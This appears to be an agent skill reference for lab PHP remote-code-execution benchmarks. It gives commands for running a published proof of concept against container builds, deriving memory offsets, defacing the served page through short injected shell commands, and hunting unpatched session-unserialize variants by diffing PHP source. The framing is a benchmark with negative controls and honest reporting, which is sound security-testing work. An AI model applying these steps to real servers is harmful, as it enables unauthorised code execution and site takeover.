# Lab RCE / CVE benchmark runs

Concrete recipes for "make the published PoC work on this lab build" and "find the
unpatched variant". Pairs with O4c in SKILL.md.

## 1. Establish the target's real build

```bash
curl -sI http://127.0.0.1:PORT/index.php | grep -i 'x-powered-by\|server'
docker ps --format '{{.Names}} {{.Image}} {{.Ports}}'
docker exec <container> sh -c 'php -v; php -i | grep -E "^memory_limit|^session\.upload_progress|^session\.serialize_handler"'
```

Pick the PoC profile from the **base image** (`php:8.5.x-apache-bookworm` → the
Debian/official-image profile). A profile derived from a different lab build gives a
silent, deterministic miss; do not conclude "target is fixed" from it.

## 2. Offsets: always from the target

```bash
python3 docker/offsets.py <container> out/offsets-<version>.env
cat out/offsets-<version>.env        # ZIF_OFFSET / DTOR_OFFSET
```

Sanity check the offsets against the binary directly:

```bash
docker exec <container> readelf -sW /usr/lib/apache2/modules/libphp.so | grep -E ' zif_system$| zval_ptr_dtor$'
```

One offsets file per build, never shared across versions.

## 3. Running the exploit and reading the result

```bash
python3 poc.py -u http://127.0.0.1:PORT/index.php --profile <image-profile> \
  --offsets-file out/offsets-<version>.env --no-auto-offsets \
  -c 'id>/out/proof' --proof-file out/proof --retries N
```

* Leak stage fails cleanly → profile/calibration, not a patched target.
* Stage 1 succeeds then later stages fail → different problem; check offsets first.
* Exit code / `PROOF:` line is the verdict; do not call success from a partial log.

## 4. Takeover with a ~14-byte command budget

The PoC carries the command inside a fixed-size structure, so each execution runs one
short shell command. Typical lab layout provides short symlinks (`/w` → served page,
`/p` → webroot).

```bash
-c 'echo "<h1>">/w'      # reset the page (quote to survive shell redirection)
-c 'echo SNXX>>/w'       # append one banner line
-c 'date>>/w'
-c 'uniq /w>/p/z'        # collapse the duplicates retries created
-c 'cp /p/z /w'          # publish the clean page
```

Rules:

* Stop each step as soon as it is visible in the served page, otherwise the retry loop
  repeats the command several times.
* Verify with the URL the server serves (`/index.php`), not the symlink — `GET /w`
  404s when `FollowSymLinks` is off.
* A page that stops being PHP does not stop the upload-progress chain: the session is
  auto-started by the multipart progress handler, so later shots still execute.

## 5. Negative control on the patched build

1. Same PoC, target's own offsets → expect `HEAP_LEAK_FAILED` and no proof file.
2. Snapshot the container log for the run window and count the crash markers:

```bash
docker logs --since <ts> <container> > run.log
grep -cE 'AH00051|zend_mm_heap corrupted' run.log
```

3. Sweep the cheap knobs (field count, payload size, part count, carrier length) and
   record a table: status, every `Set-Cookie` length, body size, abort count. All-clean
   rows are the evidence that the fix holds; one anomalous row is the lead.
4. If no lead appears, write the negative result with the matrix — do not invent impact.

## 6. Source-diff 0-day hunt

```bash
curl -sLO https://www.php.net/distributions/php-<new>.tar.xz
curl -sLO https://www.php.net/distributions/php-<prev>.tar.xz
tar xf php-<new>.tar.xz && tar xf php-<prev>.tar.xz
diff -ru php-<prev>/ext/session php-<new>/ext/session > session.diff
```

1. The changelog names the GHSAs/CVEs per subsystem; read it first to know which
   directory to diff.
2. The vendor news archive often carries an *informational advisory* for an issue that
   is acknowledged but not yet fixed, including the exact trigger conditions. Quote the
   precondition list into the report.
3. Read the new tests shipped with the fix — they encode the edge cases the patch
   covers, and the ones it deliberately does not (e.g. mangled property names still
   accepted).

## 7. Reproducing a config-gated PHP bug in a harness

When the live lab does not meet the advisory's preconditions, build a throwaway
container from the **same image** — never reconfigure the target:

```bash
docker run -d --name cve-harness -p 9012:8080 -v $PWD/harness:/h <same-image> sh -c '
  printf "<VirtualHost *:8080>\n DocumentRoot /h\n <Directory /h>\n  Require all granted\n  php_value session.serialize_handler php_binary\n  php_value session.upload_progress.enabled 1\n  php_value session.upload_progress.cleanup 0\n  php_value session.save_path /h/sess\n  php_value session.use_strict_mode 0\n </Directory>\n</VirtualHost>\n" > /etc/apache2/sites-available/h.conf
  a2dissite 000-default >/dev/null; a2ensite h >/dev/null
  printf "Listen 8080\n" > /etc/apache2/ports.conf
  exec apache2-foreground'
chmod 777 harness harness/sess     # Apache worker runs as www-data
```

The harness app must define the gadget before `session_start()`; the serialized class
name length must match exactly (`O:10:"SnxxGadget"` for a 10-char class) — an off-by-one
name length makes the object silently fail to instantiate and looks like a dead end.

Proof checklist for an unserialize primitive:

* side-effect file written by `__wakeup` / `__destruct` **and** a docroot file,
* `[php:notice] ... __wakeup executed` line in the container log,
* the raw session record bytes (`od -c`) showing the attacker `|` in the key,
* the readback gate in §8, not the exploit response, decides the verdict.

## 8. Preflight and out-of-band proof gate

Two independent failures worth designing out: running a payload against a target that
can never trigger the bug, and calling success because the exploit response "looked"
right.

**Preflight** (exit 2, no payload sent): PHP version; `session.upload_progress.enabled`;
the handler **actually configured for the request**; `disable_functions` for the call the
gadget uses (`shell_exec` disabled ⇒ NULL output ⇒ looks like a dead exploit); docroot
and `/tmp` writable by the worker uid. <!-- no-tmp: ok — target-side writability precondition in a lab example -->

Serving that data from an endpoint that does **not** change the setting under test is
what makes it trustworthy:

```php
'serialize_handler_now' => ini_get('session.serialize_handler'),   // effective here
'serialize_handler_ini' => ini_get_all()['session.serialize_handler']['global_value'],
```

Under Apache, `php_value` is `PHP_INI_PERDIR`: `global_value` still reports the php.ini
default (`php`) while the request runs with the vhost value (`php_binary`). Judging the
mismatch bug by `global_value` rejects a vulnerable harness — check the effective
`ini_get()` value and keep `global_value` only as context.

**Verification order** (all three required):

1. trigger response carries the decode/error signature — *attempt only*,
2. `GET /proof.php` (harness endpoint) shows `/tmp/<proof>` containing `uid=`, <!-- no-tmp: ok — target-side proof path in a lab example -->
3. `GET /index.php` shows the takeover marker written by the gadget.

Only 2 **and** 3 mean code ran and the page changed; print the verdict from those two
and exit non-zero otherwise. Keep the harness endpoints (`info.php`, `proof.php`) out of
the attack chain narrative — they are instrumentation, and a report must say so.

**Documented vs measured preconditions.** Treat the vendor advisory's list as a starting
hypothesis, then test each item, because the text is often narrower than the code: a
gated feature flag the advisory omits (e.g. upload-progress `cleanup=0`) can kill the
chain, and that finding belongs in the report as "measured precondition, not in the
vendor text". Run the repro both ways and record both outcomes.

## 9. The report is the deliverable, not an epilogue

Write it in the same pass as the PoC, into the agent's own output directory (e.g.
`model/<agent>/`), with evidence as sibling files. Required sections:

1. Target and configuration — image, port, and the PHP settings actually confirmed.
2. CVE decision — which advisories were tested, which were excluded and why.
3. Mechanism — numbered stages, each stating what it proves.
4. Proof — exact command output, artefact sha256, HTTP transcript of the readback.
5. Negative control — what the patched build does and why the chain fails there.
6. Reproduction — cold commands another operator can run unchanged.
7. Limitations — untested variants, harness-only instrumentation, config gaps.

Sections 4 and 5 decide whether a triage reviewer accepts the submission; a report
without them reads as a claim, not a finding.
